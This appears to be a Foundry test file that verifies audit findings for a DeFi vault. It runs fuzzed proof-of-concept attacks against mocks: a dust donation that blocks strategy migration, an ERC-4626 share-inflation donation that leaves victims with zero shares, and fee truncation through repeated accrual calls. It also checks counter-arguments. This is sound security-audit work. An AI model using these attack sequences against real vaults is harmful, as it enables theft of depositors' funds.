// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

import {TidewaterVault} from "../src/TidewaterVault.sol";
import {LendingPoolStrategy} from "../src/strategies/LendingPoolStrategy.sol";
import {IStrategy} from "../src/interfaces/IStrategy.sol";
import {MockERC20} from "./mocks/MockERC20.sol";
import {MockLendingPool} from "./mocks/MockLendingPool.sol";

/// @dev Minimal Safe-like owner that can execute several calls atomically (like Safe MultiSend).
contract BatchingOwner {
    address internal immutable signer;

    constructor() {
        signer = msg.sender;
    }

    function exec(address[] calldata targets, bytes[] calldata data) external {
        require(msg.sender == signer, "not signer");
        for (uint256 i; i < targets.length; ++i) {
            (bool ok, bytes memory ret) = targets[i].call(data[i]);
            if (!ok) {
                assembly {
                    revert(add(ret, 0x20), mload(ret))
                }
            }
        }
    }
}

/// @notice Second-pass verification of audit_findings.md: fuzzes each PoC's conditions and tests the strongest
///         counter-arguments against each finding.
contract AuditFindingsVerifyTest is Test {
    address internal owner = makeAddr("owner");
    address internal keeper = makeAddr("keeper");
    address internal guardian = makeAddr("guardian");
    address internal treasury = makeAddr("treasury");
    address internal attacker = makeAddr("attacker");
    address internal alice = makeAddr("alice");

    MockERC20 internal token;
    MockLendingPool internal pool;
    LendingPoolStrategy internal strategy;
    TidewaterVault internal vault;

    function _deploy(uint8 decimals_, uint256 aprBps, address vaultOwner) internal {
        token = new MockERC20("Token", "TKN", decimals_);
        pool = new MockLendingPool();
        pool.setApr(address(token), aprBps);
        vault = new TidewaterVault(IERC20(address(token)), "tw", "tw", vaultOwner, treasury, 1_000, type(uint256).max);
        strategy = new LendingPoolStrategy(address(token), address(vault), pool);
        vm.startPrank(vaultOwner);
        vault.setStrategy(strategy);
        vault.setKeeper(keeper);
        vault.setGuardian(guardian);
        vm.stopPrank();
    }

    function _fundDeposit(address who, uint256 amount) internal returns (uint256) {
        token.mint(who, amount);
        vm.startPrank(who);
        token.approve(address(vault), type(uint256).max);
        uint256 s = vault.deposit(amount, who);
        vm.stopPrank();
        return s;
    }

    function _accrueInterest(uint256 elapsed) internal {
        uint256 before = pool.balanceOf(address(token), address(strategy));
        skip(elapsed);
        token.mint(address(pool), pool.balanceOf(address(token), address(strategy)) - before);
    }

    function _attackerDonateToStrategy(uint256 amount) internal {
        token.mint(attacker, amount);
        vm.startPrank(attacker);
        token.approve(address(pool), amount);
        pool.supply(address(token), amount, address(strategy));
        vm.stopPrank();
    }

    /*//////////////////////////////////////////////////////////////
                                 F-01
    //////////////////////////////////////////////////////////////*/

    /// forge-config: default.fuzz.runs = 2000
    /// @dev Across any APR, elapsed time and position size, a donation of at most ceil(index) + 1 wei always makes
    ///      the old strategy non-empty after a full deallocate, and setStrategy always reverts.
    function testFuzz_F01_dustAlwaysBlocks(uint16 aprBps, uint32 elapsed, uint96 deposit) public {
        aprBps = uint16(bound(aprBps, 0, 10_000)); // 0% to 100% APR
        elapsed = uint32(bound(elapsed, 0, 5 * 365 days));
        deposit = uint96(bound(deposit, 1e6, 1e15)); // 1 to 1e9 USDC
        _deploy(6, aprBps, owner);

        _fundDeposit(alice, deposit);
        vm.prank(keeper);
        vault.allocate(deposit);
        _accrueInterest(elapsed);

        vm.prank(guardian);
        vault.deallocate(type(uint256).max);
        assertEq(strategy.totalAssets(), 0, "deallocate(max) empties the strategy without an attacker");

        uint256 index = pool.currentIndex(address(token));
        uint256 dust = index / 1e27 + 1; // smallest amount that yields >= 1 scaled unit
        _attackerDonateToStrategy(dust);
        assertGt(strategy.totalAssets(), 0);

        LendingPoolStrategy next = new LendingPoolStrategy(address(token), address(vault), pool);
        vm.prank(owner);
        vm.expectRevert(TidewaterVault.StrategyNotEmpty.selector);
        vault.setStrategy(next);
    }

    /// @dev Strongest counter-argument against F-01: an owner Safe that batches deallocate(max) + setStrategy in one
    ///      transaction. The attacker can only act before or after the batch; dust sent before the batch is swept by
    ///      deallocate(max). This PASSES, so F-01 depends on the owner NOT batching atomically.
    function test_F01_counter_atomicBatchDefeatsAttack() public {
        BatchingOwner safe = new BatchingOwner();
        _deploy(6, 1_000, address(safe));

        _fundDeposit(alice, 100_000e6);
        vm.prank(keeper);
        vault.allocate(100_000e6);
        _accrueInterest(30 days);

        // Attacker front-runs the batch with dust.
        _attackerDonateToStrategy(5);

        LendingPoolStrategy next = new LendingPoolStrategy(address(token), address(vault), pool);
        address[] memory targets = new address[](2);
        bytes[] memory data = new bytes[](2);
        targets[0] = address(vault);
        data[0] = abi.encodeCall(TidewaterVault.deallocate, (type(uint256).max));
        targets[1] = address(vault);
        data[1] = abi.encodeCall(TidewaterVault.setStrategy, (IStrategy(address(next))));
        safe.exec(targets, data);

        assertEq(address(vault.strategy()), address(next), "atomic batch migrates despite the attacker");
    }

    /// @dev Second counter-argument: can the owner just deallocate and setStrategy in two calls from the same EOA
    ///      quickly? Two transactions leave a gap the attacker can use, which the main PoC already shows. Here we
    ///      check the one thing the protocol itself could do on-chain: pause. Pausing does NOT stop the attack,
    ///      because pool.supply is external and setStrategy isn't affected by pause.
    function test_F01_counter_pauseDoesNotHelp() public {
        _deploy(6, 1_000, owner);
        _fundDeposit(alice, 100_000e6);
        vm.prank(keeper);
        vault.allocate(100_000e6);

        vm.startPrank(guardian);
        vault.pause();
        vault.deallocate(type(uint256).max); // deallocate works while paused
        vm.stopPrank();

        _attackerDonateToStrategy(2);

        vm.prank(owner);
        vm.expectRevert(TidewaterVault.StrategyNotEmpty.selector);
        vault.setStrategy(IStrategy(address(0)));
    }

    /*//////////////////////////////////////////////////////////////
                                 F-02
    //////////////////////////////////////////////////////////////*/

    /// forge-config: default.fuzz.runs = 2000
    /// @dev Exact closed form of the single-victim case: any victim deposit V <= D/2 mints 0 shares and the victim
    ///      loses all of V. The attacker recovers floor((D + V + 2) / 2).
    function testFuzz_F02_singleVictim_closedForm(uint128 donation, uint128 victim) public {
        uint256 D = bound(donation, 1e12, 1e27);
        uint256 V = bound(victim, 1, D / 2); // 2V < D + 2  =>  floor(2V / (D + 2)) == 0
        _deploy(18, 1_000, owner);

        _fundDeposit(attacker, 1);
        token.mint(attacker, D);
        vm.prank(attacker);
        token.transfer(address(vault), D);

        assertEq(_fundDeposit(alice, V), 0, "victim gets 0 shares");
        assertEq(vault.balanceOf(alice), 0);
        assertEq(vault.maxWithdraw(alice), 0, "victim can never get anything back");

        vm.prank(attacker);
        uint256 out = vault.redeem(1, attacker, attacker);
        assertEq(out, (D + V + 2) / 2, "attacker recovers half of everything");
    }

    /// forge-config: default.fuzz.runs = 1000
    /// @dev Multi-victim: once the zero-share deposits add up to more than the donation, the attacker profits.
    ///      Victim sizes are random fractions (1%..99%) of the largest deposit that still rounds to zero.
    function testFuzz_F02_multiVictim_profitableOnceDepositsExceedDonation(uint128 donation, uint256 seed) public {
        uint256 D = bound(donation, 1e15, 1e24);
        _deploy(18, 1_000, owner);

        _fundDeposit(attacker, 1);
        token.mint(attacker, D);
        vm.prank(attacker);
        token.transfer(address(vault), D);

        uint256 lost;
        for (uint256 i; lost <= D + 2; ++i) {
            uint256 maxZero = (vault.totalAssets() + 1) / 2; // V < (TA + 1) / 2 -> 0 shares
            uint256 pct = bound(uint256(keccak256(abi.encode(seed, i))), 1, 99);
            uint256 V = maxZero * pct / 100;
            if (V == 0) V = 1;
            address victim = address(uint160(0x1000 + i));
            assertEq(_fundDeposit(victim, V), 0);
            lost += V;
        }

        vm.prank(attacker);
        uint256 out = vault.redeem(1, attacker, attacker);
        assertGt(out, D + 1, "attacker profits");
    }

    /// @dev Counter-argument check: is the zero-share behavior a general ERC-4626 property that would also hit the
    ///      intended USDC deployment? No. With offset 12, a victim depositing 1 wei still gets shares unless the
    ///      attacker donates ~1e12x more, so F-02 is specific to offset 0.
    function test_F02_counter_usdcOneWeiStillGetsShares() public {
        _deploy(6, 1_000, owner);
        _fundDeposit(attacker, 1);
        token.mint(attacker, 1_000_000e6);
        vm.prank(attacker);
        token.transfer(address(vault), 1_000_000e6); // 1M USDC donation
        assertGt(_fundDeposit(alice, 1), 0, "even a 1 wei deposit gets shares");
    }

    /*//////////////////////////////////////////////////////////////
                                 F-03
    //////////////////////////////////////////////////////////////*/

    /// forge-config: default.fuzz.runs = 200
    /// @dev Whenever per-accrual yield is < 10 wei (10% fee), the fee is exactly 0 and the yield is gone from the
    ///      fee base for good, even though a single accrual over the same period would charge a fee.
    function testFuzz_F03_truncation(uint64 tvl, uint8 blockTime) public {
        uint256 T = bound(tvl, 100e6, 5_000e6); // 100 to 5,000 USDC
        uint256 bt = bound(blockTime, 1, 12);
        _deploy(6, 1_000, owner);
        _fundDeposit(alice, T);
        vm.prank(keeper);
        vault.allocate(T);

        uint256 rounds = 300;
        uint256 snap = vm.snapshotState();
        _accrueInterest(rounds * bt);
        vault.accrueFee();
        uint256 baseline = vault.balanceOf(treasury);
        vm.revertToState(snap);

        bool allSub10 = true;
        for (uint256 i; i < rounds; ++i) {
            uint256 before = vault.totalAssets();
            _accrueInterest(bt);
            if (vault.totalAssets() - before >= 10) allSub10 = false;
            vm.prank(attacker);
            vault.accrueFee();
        }
        uint256 poked = vault.balanceOf(treasury);

        // (Early-minted fee shares compound, so "poked <= baseline" isn't a valid general claim; only the
        //  sub-10-wei regime is asserted.)
        if (allSub10) {
            assertEq(poked, 0, "sub-10-wei accruals always charge exactly 0");
            if (rounds * bt * T * 1_000 / 10_000 / 365 days >= 10) assertGt(baseline, 0, "single accrual charges");
        }
    }
}
